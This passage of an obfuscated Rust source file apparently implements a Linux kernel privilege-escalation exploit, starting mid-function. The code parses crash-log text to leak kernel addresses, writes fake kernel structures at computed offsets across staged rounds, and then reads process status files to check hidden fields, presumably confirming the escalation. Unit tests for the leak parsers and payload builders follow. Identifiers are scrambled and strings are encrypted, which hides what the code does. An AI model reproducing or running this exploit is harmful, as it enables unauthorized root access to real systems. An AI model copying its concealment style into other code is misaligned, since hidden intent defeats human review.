                let s3qlxi = l492og(i0q1nu.x6jjtb[5].load(Ordering::Relaxed), i0q1nu.sbvzjq[5].load(Ordering::Relaxed));
                crate::q7k::f13(
                    crate::s!(KHB9VPAC),
                    &[
                        &qyrisi, &oiyyvf,
                        &vjvwpk(i0q1nu.wvsjs4[1].load(Ordering::Relaxed).saturating_sub(i0q1nu.x6jjtb[1].load(Ordering::Relaxed)) as u64),
                        &(t8t3m3 / 1000), &nurgo1, &qbtb4z, &c0dd1c, &zr0y84,
                        &(k9qx5o / 1000), &(sndku2 / 1000), &g7d9fq, &rog8ls, &c49f33,
                        &w05cxv.len(), &pbmppq, &of2jl6, &z032c6, &nal3ai, &bcg9pk, &s3qlxi, &vx9qkz, &usg2nt,
                    ],
                );

                if !w05cxv.is_empty() {
                    n8rn6t += 1;
                    for qmbylv in w05cxv.iter().take(40) {
                        let ue7utp = qmbylv.z4xv1m / t46jnp();
                        let kvbdvb = qmbylv.z4xv1m % t46jnp();
                        let pvy4wc = if qmbylv.eyhxhs == 0 {
                            crate::q7k::f8(crate::s!(KYZLGXPJ))
                        } else {
                            crate::q7k::f8(crate::s!(KZWWBFT2))
                        };
                        crate::q7k::f13(
                            crate::s!(KKETMDHT),
                            &[
                                &pvy4wc, &X9(qmbylv.z4xv1m as u64), &ue7utp, &X9(kvbdvb as u64),
                                &X9(qmbylv.okqk2y), &X9(qmbylv.aibl7o),
                            ],
                        );
                    }
                    if usm5cl == 1 {
                        let (bhcqk8, duj7s0) = match j0zqzc(&w05cxv) {
                            Some(v) => v,
                            None => {
                                crate::q7k::f13(
                                    crate::s!(KYTLRGWS),
                                    &[&qyrisi, &oiyyvf, &w05cxv.len()],
                                );
                                break 'rounds;
                            }
                        };
                        let d7jzx7 = std::process::id();
                        let mut apeqyw = i0q1nu.vvidvd.load(Ordering::Acquire);
                        for _ in 0..1000 {
                            if apeqyw != 0 {
                                break;
                            }
                            thread::sleep(std::time::Duration::from_millis(1));
                            apeqyw = i0q1nu.vvidvd.load(Ordering::Acquire);
                        }
                        let n31482 = if bhcqk8 == 0 {
                            crate::q7k::f8(crate::s!(KYZLGXPJ))
                        } else {
                            crate::q7k::f8(crate::s!(KZWWBFT2))
                        };
                        crate::q7k::f13(
                            crate::s!(KNSJXNYS),
                            &[
                                &qyrisi, &oiyyvf, &pbmppq, &w05cxv.len(), &d7jzx7, &apeqyw, &n31482,
                                &duj7s0, &sebtb1(ulcnx5),
                            ],
                        );
                        let mut nyht3n: Option<(u64, u64, u64)> = None;
                        let mut e6byw0: i32 = 0;
                        let g1lbjy = s83ruy();
                        let mut jfg1du = 0u32;
                        for _try in 0..100 {
                            jfg1du += 1;
                            match waki94(apeqyw) {
                                Ok(Some(v)) => {
                                    nyht3n = Some(v);
                                    break;
                                }
                                Ok(None) => {}
                                Err(uo92ta) => {
                                    e6byw0 = uo92ta;
                                }
                            }
                            thread::sleep(std::time::Duration::from_millis(20));
                        }
                        crate::q7k::f13(
                            crate::s!(KPDZ9A34),
                            &[
                                &d7jzx7, &apeqyw, &jfg1du,
                                &(vjvwpk(s83ruy().saturating_sub(g1lbjy)) / 1000),
                                &nyht3n.is_some(), &sebtb1(ulcnx5),
                            ],
                        );
                        match nyht3n {
                            Some((zz03p4, scthnd, gi6l49)) if zz03p4 == scthnd && u3eizm(zz03p4) && r5fw1z(gi6l49) => {
                                let it3y1e = (duj7s0 as u64).checked_mul(QWRVN as u64);
                                let arudbn = it3y1e.and_then(|sp| gi6l49.checked_sub(sp));
                                let ty7agk = lrx8bf(zz03p4, scthnd, gi6l49, duj7s0 as u64);
                                let pqpa71 = ty7agk.is_some();
                                let a5v7nq = i1zgn2();
                                let uhvm5c = a5v7nq == h8f1jr;
                                if !pqpa71 || !uhvm5c {
                                    crate::q7k::f13(
                                        crate::s!(K9C649BX),
                                        &[
                                            &d7jzx7, &apeqyw, &X9(zz03p4), &X9(scthnd), &X9(gi6l49),
                                            &duj7s0, &X9(arudbn.unwrap_or(0)), &pqpa71, &uhvm5c,
                                        ],
                                    );
                                    break 'rounds;
                                }
                                let wgixbg = match ty7agk {
                                    Some(v) => v,
                                    None => break 'rounds,
                                };
                                let is4i15 = if bhcqk8 == 0 { ok1loz } else { oqevhw };
                                let s7rb2p = wgixbg + gtoy32(6);
                                let afhoqe = wgixbg + gtoy32(7);
                                let ghc2mw = wgixbg + gtoy32(8);
                                let pn6230 = wgixbg + gtoy32(9);
                                let k2hmab = wgixbg + gtoy32(10);
                                let c3mnip = wgixbg + gtoy32(11);
                                let wzc2k3 = wgixbg + gtoy32(12);
                                krxvpj(
                                    is4i15, s7rb2p, afhoqe, ghc2mw, pn6230, k2hmab, c3mnip,
                                    wzc2k3, sfcqke, btzapv, zen48t,
                                );
                                let zcs5h6 = QKOLU { ojz0b3: i4v1hg, iduy2v: s7rb2p, kukucu: ycew92, sbvzjq: iefxkm };
                                bgwr2v = r92eoj(&zcs5h6, d9zw62);
                                n40m0k = hs9004(&zcs5h6, zz03p4, wzc2k3);
                                vv5yiv = is4i15;
                                rhv8y2 = wgixbg;
                                usg2nt = 0;
                                l7kc2p = zz03p4;
                                usm5cl = 2;
                                i0q1nu.mhex8a.store(true, Ordering::Release);
                                crate::q7k::f13(
                                    crate::s!(KP87L2BY),
                                    &[
                                        &d7jzx7, &apeqyw, &X9(zz03p4), &X9(scthnd), &X9(gi6l49), &e6byw0,
                                        &duj7s0, &X9(wgixbg), &X9(is4i15 as u64), &X9(wzc2k3),
                                        &sebtb1(ulcnx5),
                                    ],
                                );
                                crate::q7k::f13(
                                    crate::s!(K23TXPS4),
                                    &[
                                        &qyrisi, &(oiyyvf + 1), &X9(i4v1hg), &X9(s7rb2p), &X9(afhoqe),
                                        &X9(wzc2k3), &X9(ghc2mw), &X9(pn6230), &tmzzkq(), &sebtb1(ulcnx5),
                                    ],
                                );
                                oiyyvf += 1;
                                continue;
                            }
                            Some((zz03p4, scthnd, gi6l49)) => {
                                crate::q7k::f13(
                                    crate::s!(K2WPV4XT),
                                    &[
                                        &d7jzx7, &apeqyw, &X9(zz03p4), &X9(scthnd), &X9(gi6l49),
                                        &u3eizm(zz03p4), &r5fw1z(gi6l49), &e6byw0,
                                    ],
                                );
                                break 'rounds;
                            }
                            None => {
                                crate::q7k::f13(
                                    crate::s!(K4XAHBWV),
                                    &[&d7jzx7, &apeqyw, &e6byw0],
                                );
                                break 'rounds;
                            }
                        }
                    } else {
                        let (bhcqk8, duj7s0) = match j0zqzc(&w05cxv) {
                            Some(v) => v,
                            None => {
                                crate::q7k::f13(
                                    crate::s!(KA5777MY),
                                    &[&qyrisi, &oiyyvf, &usg2nt, &w05cxv.len()],
                                );
                                break 'rounds;
                            }
                        };
                        let pvy4wc = if bhcqk8 == 0 {
                            crate::q7k::f8(crate::s!(KYZLGXPJ))
                        } else {
                            crate::q7k::f8(crate::s!(KZWWBFT2))
                        };
                        let m0t7mo = v8bslc(&w05cxv, 0x70);
                        let qbcn0a = v8bslc(&w05cxv, 0x20);
                        if usg2nt == 0 {
                            if m0t7mo {
                                crate::q7k::f13(
                                    crate::s!(KYLATF97),
                                    &[
                                        &qyrisi, &oiyyvf, &duj7s0, &pvy4wc, &qbcn0a, &tmzzkq(),
                                        &w05cxv.len(), &sebtb1(ulcnx5),
                                    ],
                                );
                                let kgtasg = rhv8y2 + gtoy32(10);
                                rrev9y(vv5yiv, d9zw62, kgtasg);
                                usg2nt = 1;
                                crate::q7k::f13(
                                    crate::s!(KL4CL2WX),
                                    &[
                                        &qyrisi, &(oiyyvf + 1), &tmzzkq(), &X9(d9zw62.wrapping_sub(8)),
                                        &X9(kgtasg), &sebtb1(ulcnx5),
                                    ],
                                );
                            } else {
                                crate::q7k::f13(
                                    crate::s!(KZ63RXHQ),
                                    &[
                                        &qyrisi, &oiyyvf, &duj7s0, &pvy4wc, &tmzzkq(), &w05cxv.len(),
                                        &sebtb1(ulcnx5),
                                    ],
                                );
                            }
                            oiyyvf += 1;
                            continue;
                        } else if usg2nt == 1 {
                            if m0t7mo {
                                crate::q7k::f13(
                                    crate::s!(KMCT9LSV),
                                    &[
                                        &qyrisi, &oiyyvf, &duj7s0, &pvy4wc, &qbcn0a, &X9(l7kc2p),
                                        &tmzzkq(), &w05cxv.len(), &i0q1nu.cftn6b.load(Ordering::Acquire),
                                        &i0q1nu.nlf4ih.load(Ordering::Acquire), &sebtb1(ulcnx5),
                                    ],
                                );
                                let o928h1 = s83ruy() as i64 + yux7ti(500_000_000);
                                while !i0q1nu.nlf4ih.load(Ordering::Acquire) && (s83ruy() as i64) < o928h1 {
                                    thread::sleep(std::time::Duration::from_millis(1));
                                }
                                crate::q7k::f13(
                                    crate::s!(K5VGATBY),
                                    &[
                                        &qyrisi, &oiyyvf, &i0q1nu.cftn6b.load(Ordering::Acquire),
                                        &i0q1nu.nlf4ih.load(Ordering::Acquire), &i0q1nu.ahtad3.load(Ordering::Relaxed),
                                        &i0q1nu.cmzlme.load(Ordering::Relaxed), &i0q1nu.fe7joq.load(Ordering::Relaxed),
                                        &i0q1nu.w54dtv.load(Ordering::Relaxed), &i0q1nu.h324bk.load(Ordering::Relaxed),
                                        &i0q1nu.ffxufx.load(Ordering::Relaxed), &i0q1nu.igm12t.load(Ordering::Relaxed),
                                        &i0q1nu.jae6s6.load(Ordering::Relaxed), &i0q1nu.wdovtn.load(Ordering::Relaxed),
                                        &i0q1nu.zw3rad.load(Ordering::Relaxed), &i0q1nu.ef25hq.load(Ordering::Relaxed),
                                        &i0q1nu.v9jams.load(Ordering::Relaxed), &i0q1nu.i6k8qm.load(Ordering::Relaxed),
                                        &i0q1nu.sbn30j.load(Ordering::Relaxed), &i0q1nu.vx9qcw.load(Ordering::Relaxed),
                                        &tmzzkq(), &(i1zgn2() == h8f1jr), &sebtb1(ulcnx5),
                                    ],
                                );
                                let erfiup = i0q1nu.ahtad3.load(Ordering::Relaxed);
                                let ii390m = crate::q7k::f12(crate::s!(K8KWXKKU), &[&erfiup]);
                                match std::fs::read_to_string(&ii390m) {
                                    Ok(eunpn8) => {
                                        let mut bcu0cy = 0usize;
                                        let nqvh2w = [
                                            crate::s!(K7K4M575), crate::s!(KVR4W3FY), crate::s!(K7N5J7ZT),
                                            crate::s!(KFQNBANG), crate::s!(KQPCR5SU), crate::s!(KQ73TD7Y),
                                            crate::s!(KNT3WFBL), crate::s!(K2SW5QC6),
                                            crate::s!(KXA4DMBX), crate::s!(K4G5Q7YG),
                                        ];
                                        for a2h0mf in eunpn8.lines() {
                                            if nqvh2w.iter().any(|p| a2h0mf.starts_with(crate::q7k::f8(*p))) {
                                                crate::q7k::f13(crate::s!(KDKVZENZ), &[&a2h0mf]);
                                                bcu0cy += 1;
                                            }
                                        }
                                        crate::q7k::f13(
                                            crate::s!(KW5RTRTE),
                                            &[&ii390m, &eunpn8.len(), &bcu0cy],
                                        );
                                    }
                                    Err(uo92ta) => {
                                        crate::q7k::f13(
                                            crate::s!(KNBT64K3),
                                            &[&ii390m, &uo92ta.raw_os_error().unwrap_or(0), &X4(&uo92ta)],
                                        );
                                    }
                                }
                                let roy87x = crate::q7k::f12(crate::s!(KRVCH7PD), &[&erfiup]);
                                match std::fs::read_to_string(&roy87x) {
                                    Ok(qkxu3w) => {
                                        crate::q7k::f13(
                                            crate::s!(K4K4MVU5),
                                            &[
                                                &roy87x,
                                                &qkxu3w.trim_end_matches(|v5u75k: char| v5u75k == '\0' || v5u75k == '\n' || v5u75k == '\r'),
                                            ],
                                        );
                                    }
                                    Err(uo92ta) => {
                                        crate::q7k::f13(
                                            crate::s!(KZGGQEHP),
                                            &[&roy87x, &uo92ta.raw_os_error().unwrap_or(0), &X4(&uo92ta)],
                                        );
                                    }
                                }
                                break 'rounds;
                            } else {
                                crate::q7k::f13(
                                    crate::s!(KS6TEPKR),
                                    &[
                                        &qyrisi, &oiyyvf, &duj7s0, &pvy4wc, &qbcn0a, &tmzzkq(),
                                        &w05cxv.len(), &sebtb1(ulcnx5),
                                    ],
                                );
                                oiyyvf += 1;
                                continue;
                            }
                        } else {
                            break 'rounds;
                        }
                    }
                }
                oiyyvf += 1;
            }

            for wzdxus in 0..qoe4lu {
                if wzdxus % a1l6j8() == 0 && rjzf6y[wzdxus] >= 0 {
                    unsafe { x1c5s6(rjzf6y[wzdxus]); }
                    rjzf6y[wzdxus] = -1;
                }
            }
            crate::q7k::f13(
                crate::s!(KV9XTJVS),
                &[&wzg5qg, &d88t5a, &gmbenq, &ieaeo1, &sebtb1(ulcnx5)],
            );
        }

        crate::q7k::f13(
            crate::s!(KU858NDZ),
            &[
                &gmbenq, &n8rn6t, &atevkw, &hiasu2, &tzcow8, &bhuble.len(),
                &tmzzkq(), &b40k2e(), &sebtb1(ulcnx5), &l1p92e,
            ],
        );
        i0q1nu.o8jra2.store(true, Ordering::Relaxed);
        i0q1nu.c6aha8.fetch_add(1, Ordering::Release);
        for dt8q1w in bs39rg {
            let _ = dt8q1w.join();
        }
        unsafe {
            if fhwjhq >= 0 {
                x1c5s6(fhwjhq);
            }
            x1c5s6(nx9no1);
        }
        let _ = mem::size_of::<R8C2O>();
    }
}

#[cfg(not(target_os = "linux"))]
pub fn mpfr2e() {
    eprintln!("unsupported host");
}

#[cfg(target_os = "linux")]
pub use m4k9b::mpfr2e;

#[cfg(test)]
mod tests {
    use super::*;

    fn wouiir() {
        crate::q7k::f7().unwrap();
    }

    #[test]
    fn gr5udk() {
        wouiir();
        assert_eq!(wquqbm("0x1f"), Some(0x1f));
        assert_eq!(wquqbm("0X2A"), Some(0x2a));
        assert_eq!(wquqbm("ff"), Some(0xff));
        assert_eq!(wquqbm("xyz"), None);
        let fsnyzo = String::from("auto");
        let e653g0 = String::from("nothex");
        let cb9p4l = String::from("  ");
        let euiazn = String::from("0x0");
        let x93ugd = String::from("0x1234");
        assert_eq!(qfihnq(None), None);
        assert_eq!(qfihnq(Some(&fsnyzo)), None);
        assert_eq!(qfihnq(Some(&e653g0)), None);
        assert_eq!(qfihnq(Some(&cb9p4l)), None);
        assert_eq!(qfihnq(Some(&euiazn)), None);
        assert_eq!(qfihnq(Some(&x93ugd)), Some(0x1234));
        assert_eq!(qfihnq(Some(&String::from("0"))), None);
    }

    #[test]
    fn gw93g5() {
        assert!(u7crii("01234567-89ab-cdef-0123-456789abcdef"));
        assert!(u7crii("FEDCBA98-7654-3210-FEDC-BA9876543210"));
        assert!(!u7crii(""));
        assert!(!u7crii("0123456789abcdeffedcba9876543210"));
        assert!(!u7crii("01234567-89ab-cdef-0123-456789abcdeg"));
        assert!(!u7crii("01234567-89ab-cdef-0123-456789abcdef-"));
    }

    #[test]
    fn btql2y() {
        wouiir();
        let v58gy9 = crate::q7k::f8(crate::s!(KHUJSBDS));
        let t4ys5b = crate::q7k::f8(crate::s!(KXKGXR5E));
        let qf6xtj = crate::q7k::f8(crate::s!(KNMWSES5));
        let zxqbij = crate::q7k::f8(crate::s!(KAFBB8KR));
        let nuvogb = crate::q7k::f8(crate::s!(K6GJ97CQ));
        let s0p7n2 = format!("{:016x}", 0xffff_ffc0_0010_0000u64);
        let q5r8m1 = format!("{:016x}", 0xffff_ffc0_0020_3040u64);
        let k6w1ds = format!(
            "{v58gy9} 5 PID: 10 at {t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n{zxqbij} 1234\n{v58gy9} 5 PID: 11\n{nuvogb} {q5r8m1}\n"
        );
        assert_eq!(i36ddk(&k6w1ds), Some(0xffff_ffc0_0010_0000));
        let r2le75 = format!("random\n{t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n{zxqbij}\n");
        assert_eq!(i36ddk(&r2le75), None);
        let pgvix0 = format!("{v58gy9} 5 PID: 10 {t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n");
        assert_eq!(i36ddk(&pgvix0), Some(0xffff_ffc0_0010_0000));
        let sapy69 = format!("{v58gy9} 5 PID: 10\n{t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n");
        assert_eq!(i36ddk(&sapy69), None);
        let pmqpws = format!("{v58gy9} 5 PID: 10\n{t4ys5b}\n{zxqbij}\n");
        assert_eq!(i36ddk(&pmqpws), None);
        let q3ssm6 = format!("{v58gy9} 5 PID: 10 {t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n{zxqbij}\n{v58gy9} 5 PID: 11 {t4ys5b}\n{qf6xtj}\n{nuvogb} ffffffc0deadbeef\n{zxqbij}\n");
        assert_eq!(i36ddk(&q3ssm6), Some(0xffff_ffc0_dead_beef));
        let gave3l = format!("{v58gy9} 5 PID: 10 {t4ys5b} {qf6xtj}\n{nuvogb} {s0p7n2}\n{zxqbij}\n");
        assert_eq!(i36ddk(&gave3l), Some(0xffff_ffc0_0010_0000));
        let rfhmjz = format!("{v58gy9} 5 PID: 10 {t4ys5b}\n{nuvogb} {s0p7n2}\n{zxqbij}\n");
        assert_eq!(i36ddk(&rfhmjz), None);
        let tldase = format!("{v58gy9} 5 PID: 10 {t4ys5b}\n{qf6xtj}\n{nuvogb} {s0p7n2}\n{zxqbij}\n{v58gy9} 5 PID: 11 {t4ys5b}\n{nuvogb} ffffffc0deadbeef\n{zxqbij}\n");
        assert_eq!(i36ddk(&tldase), Some(0xffff_ffc0_0010_0000));
    }

    #[test]
    fn huv0ow() {
        wouiir();
        let v58gy9 = crate::q7k::f8(crate::s!(KHUJSBDS));
        let zxqbij = crate::q7k::f8(crate::s!(KAFBB8KR));
        let q8opmq = crate::q7k::f8(crate::s!(KYKMTR88));
        let gwhmrb = crate::q7k::f8(crate::s!(KCR7Z8XP));
        let liox2v = crate::q7k::f8(crate::s!(K2T3ASZD));
        let gurk8b = 4242u32;
        let s8ihry = 0xffff_ff84_2210_0000u64;
        let a3bpe9 = 0xffff_ff82_0400_0b80u64;
        let h0r5n1 = format!("{:016x}", s8ihry);
        let h0r5n2 = format!("{:016x}", s8ihry + 0x1_0000);
        let h0r5n3 = format!("{:016x}", a3bpe9);
        let vuhts1 = format!("{v58gy9} 5 PID: {gurk8b}");
        let l7t4eu = format!("{v58gy9} 5 PID: 9999");
        let k6w1ds = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n2}\n{liox2v} {h0r5n3}\n{zxqbij}\n"
        );
        assert_eq!(urbm2b(&k6w1ds, gurk8b), None);
        let zxb9z6 = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{zxqbij}\n"
        );
        assert_eq!(urbm2b(&zxb9z6, gurk8b), Some((s8ihry, s8ihry, a3bpe9)));
        let syxj2p = format!(
            "{l7t4eu}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{zxqbij}\n"
        );
        assert_eq!(urbm2b(&syxj2p, gurk8b), None);
        let ab06dp = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n"
        );
        assert!(urbm2b(&ab06dp, gurk8b).is_some());
        let mw7p1d = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{zxqbij}\n{l7t4eu}\n{q8opmq} 1\n{gwhmrb} 2\n{liox2v} 3\n{zxqbij}\n"
        );
        assert!(urbm2b(&mw7p1d, gurk8b).is_some());
        let tisv63 = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{zxqbij}\n{l7t4eu}\n{q8opmq} 1\n{gwhmrb} 1\n{liox2v} 2\n{zxqbij}\n"
        );
        assert!(urbm2b(&tisv63, gurk8b).is_some());
        let fts7zr = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{l7t4eu}\n{q8opmq} 1\n{gwhmrb} 1\n{liox2v} 2\n{zxqbij}\n"
        );
        assert_eq!(urbm2b(&fts7zr, gurk8b), None);
        let o5pf6b = format!(
            "{vuhts1}\n{q8opmq} {h0r5n1}\n{gwhmrb} {h0r5n1}\n{liox2v} {h0r5n3}\n{l7t4eu}\n{q8opmq} 3\n{gwhmrb} 3\n{liox2v} 4\n"
        );
        assert_eq!(urbm2b(&o5pf6b, gurk8b), None);
    }

    #[test]
    fn xulith() {
        wouiir();
        let k0a7m2 = 0x20_0000u64;
        let b3n8r4 = crate::q7v::f9(crate::q7v::V3, &[k0a7m2]).unwrap();
        let tn2xwq = tn2iad(crate::q7v::V2, b3n8r4[2]);
        assert_eq!(tn2xwq[0], 1);
        assert_eq!(tn2xwq[1], k0a7m2);
        let o92k4s = tn2iad(crate::q7v::V3, k0a7m2);
        assert_eq!(tn2xwq, o92k4s);
        let vem7yx = tn2iad(crate::q7v::V3, 0x20_0001);
        assert_eq!(vem7yx[0], 0);
        let bi8gnl = tn2iad(crate::q7v::V3, 0);
        assert_eq!(bi8gnl[0], 0);
    }

    #[test]
    fn ard2j8() {
        wouiir();
        let js9jii = ppki3e(0x1234_5678_9abc_def0);
        assert_eq!(js9jii & 0xffff_ffff, 0x9abc_def0);
        assert_eq!(js9jii & 0xffff_ffff_0000_0000, gtoy32(1) & 0xffff_ffff_0000_0000);
        assert!(ffbtqc(0));
        assert!(ffbtqc(u64::MAX));
        assert!(ffbtqc(0xdead_beef));
        let pxy03b = cosg49(1);
        let rpmujk = cosg49(2);
        assert_ne!(pxy03b, rpmujk);
    }

    #[test]
    fn tspd7e() {
        wouiir();
        let s0s5w6 = mwvm4c(0x1111, 0x2222, 0, 0x3333);
        assert_eq!(u32::from_le_bytes(s0s5w6[0x80..0x84].try_into().unwrap()), 0x7fff_ffff);
        assert_eq!(u64::from_le_bytes(s0s5w6[0x2b8..0x2c0].try_into().unwrap()), 0x2222);
        assert_eq!(u64::from_le_bytes(s0s5w6[0xd8..0xe0].try_into().unwrap()), 0x1111);
        assert_eq!(u64::from_le_bytes(s0s5w6[0x290..0x298].try_into().unwrap()), 0x1113);
        assert_eq!(u32::from_le_bytes(s0s5w6[0x100..0x104].try_into().unwrap()), 0x7fff_ffff);
        let utk521 = mwvm4c(0x1111, 0x2222, 1, 0x3333);
        assert_eq!(u64::from_le_bytes(utk521[0x28..0x30].try_into().unwrap()), 0x3333);
        assert_eq!(u32::from_le_bytes(utk521[0x148..0x14c].try_into().unwrap()), 0);
        let k73xle = mwvm4c(0x1111, 0x2222, 9, 0x3333);
        assert_eq!(u64::from_le_bytes(k73xle[0xd8..0xe0].try_into().unwrap()), 0);
        let l8noem = QKOLU { ojz0b3: 0x44, iduy2v: 0x55, kukucu: 0x66, sbvzjq: 0x77 };
        let zv3fhk = yqkaw3(&l8noem);
        assert_eq!(u64::from_le_bytes(zv3fhk[0x28..0x30].try_into().unwrap()), 0x55);
        assert_eq!(u64::from_le_bytes(zv3fhk[0x30..0x38].try_into().unwrap()), 0x66);
        assert_eq!(u64::from_le_bytes(zv3fhk[0xd8..0xe0].try_into().unwrap()), 0x77);
        let gpiud0 = r92eoj(&l8noem, 0x1000);
        assert_eq!(u64::from_le_bytes(gpiud0[0x70..0x78].try_into().unwrap()), 0x1004);
        assert_eq!(u64::from_le_bytes(gpiud0[0x20..0x28].try_into().unwrap()), 0);
        let y8tr2z = hs9004(&l8noem, 0x8000_0000, 0x9000);
        assert_eq!(u64::from_le_bytes(y8tr2z[0x70..0x78].try_into().unwrap()), 0x8000_0000 + gtoy32(15));
        assert_eq!(u64::from_le_bytes(y8tr2z[0x68..0x70].try_into().unwrap()), 0x9000);
        assert_eq!(u64::from_le_bytes(y8tr2z[0x20..0x28].try_into().unwrap()), 0x8000_0000 + gtoy32(16));
    }

    #[test]
    fn zzhqkl() {
        wouiir();
        let azle3a = gtoy32(4) as usize;
        let mut l4sh4m = vec![0u8; azle3a];
        let rabdd6 = 0xffff_ff80_0400_0000u64;
        krxvpj(
            l4sh4m.as_mut_ptr(), rabdd6 + gtoy32(6), rabdd6 + gtoy32(7), rabdd6 + gtoy32(8),
            rabdd6 + gtoy32(9), rabdd6 + gtoy32(10), rabdd6 + gtoy32(11), rabdd6 + gtoy32(12),
            0xaaaa, 0xbbbb, 0xcccc,
        );
        let b74m3x = gtoy32(12) as usize;
        assert_eq!(u32::from_le_bytes(l4sh4m[b74m3x..b74m3x + 4].try_into().unwrap()), gtoy32(14) as u32);
        assert_eq!(u64::from_le_bytes(l4sh4m[b74m3x + 0x30..b74m3x + 0x38].try_into().unwrap()), gtoy32(13));
        assert_eq!(u64::from_le_bytes(l4sh4m[b74m3x + 0x78..b74m3x + 0x80].try_into().unwrap()), rabdd6 + gtoy32(11));
        assert_eq!(u64::from_le_bytes(l4sh4m[b74m3x + 0x80..b74m3x + 0x88].try_into().unwrap()), 0xaaaa);
        assert_eq!(u64::from_le_bytes(l4sh4m[b74m3x + 0x88..b74m3x + 0x90].try_into().unwrap()), 0xbbbb);
        assert_eq!(u64::from_le_bytes(l4sh4m[b74m3x + 0x90..b74m3x + 0x98].try_into().unwrap()), 0xcccc);
        let zlpn2r = gtoy32(7) as usize;
        assert_eq!(u64::from_le_bytes(l4sh4m[zlpn2r..zlpn2r + 8].try_into().unwrap()), rabdd6 + gtoy32(8));
        let bo2qx4 = gtoy32(8) as usize;
        assert_eq!(u32::from_le_bytes(l4sh4m[bo2qx4 + 8..bo2qx4 + 12].try_into().unwrap()), 1);
        let kkoc4q = gtoy32(11) as usize;
        assert_eq!(u32::from_le_bytes(l4sh4m[kkoc4q..kkoc4q + 4].try_into().unwrap()), 1);
        let q8c0de = 0xffff_ff84_1234_5678u64;
        rrev9y(l4sh4m.as_mut_ptr(), q8c0de, rabdd6 + gtoy32(10));
        assert_eq!(u64::from_le_bytes(l4sh4m[zlpn2r..zlpn2r + 8].try_into().unwrap()), q8c0de.wrapping_sub(8));
        assert_eq!(u64::from_le_bytes(l4sh4m[zlpn2r + 8..zlpn2r + 16].try_into().unwrap()), rabdd6 + gtoy32(10));

        let mut orozco = vec![0u8; azle3a];
        let k3utxn = r92eoj(&QKOLU { ojz0b3: 0x44, iduy2v: 0x55, kukucu: 0x66, sbvzjq: 0x77 }, 0x1000);
        h3ar5s(orozco.as_mut_ptr(), azle3a, &k3utxn);
        let mut i7lbgy = Vec::new();
        old29h(orozco.as_mut_ptr(), &k3utxn, 0, &mut i7lbgy);
        assert!(i7lbgy.is_empty());
        orozco[0x4c0 + 0x28] ^= 1;
        old29h(orozco.as_mut_ptr(), &k3utxn, 1, &mut i7lbgy);
        assert_eq!(i7lbgy.len(), 1);
        assert_eq!(i7lbgy[0].eyhxhs, 1);
        assert_eq!(i7lbgy[0].z4xv1m, 0x4c0 + 0x28);
        assert_eq!(j0zqzc(&i7lbgy), Some((1, 1)));
        i7lbgy.push(QOAQE { eyhxhs: 0, z4xv1m: 0x4c0 + 0x30, okqk2y: 1, aibl7o: 2 });
        assert_eq!(j0zqzc(&i7lbgy), None);
        let nbs1kw = vec![QOAQE { eyhxhs: 0, z4xv1m: 0x70, okqk2y: 0, aibl7o: 1 }];
        assert!(v8bslc(&nbs1kw, 0x70));
        assert!(!v8bslc(&nbs1kw, 0x20));
    }

    #[test]
    fn c71um5() {
        wouiir();
        let eg618g = 0xffff_ff80_0400_0000u64;
        let m2xgu9 = 5u64;
        let liox2v = eg618g + m2xgu9 * gtoy32(3);
        let y7ioo6 = 0xffff_ff84_2210_0000u64;
        assert_eq!(lrx8bf(y7ioo6, y7ioo6, liox2v, m2xgu9), Some(eg618g));
        assert_eq!(lrx8bf(y7ioo6, y7ioo6 + 1, liox2v, m2xgu9), None);
        assert_eq!(lrx8bf(y7ioo6, y7ioo6, liox2v + 8, m2xgu9), None);
        assert_eq!(lrx8bf(y7ioo6, y7ioo6, liox2v, m2xgu9 + 1), None);
        assert_eq!(lrx8bf(0, 0, liox2v, m2xgu9), None);
    }
}
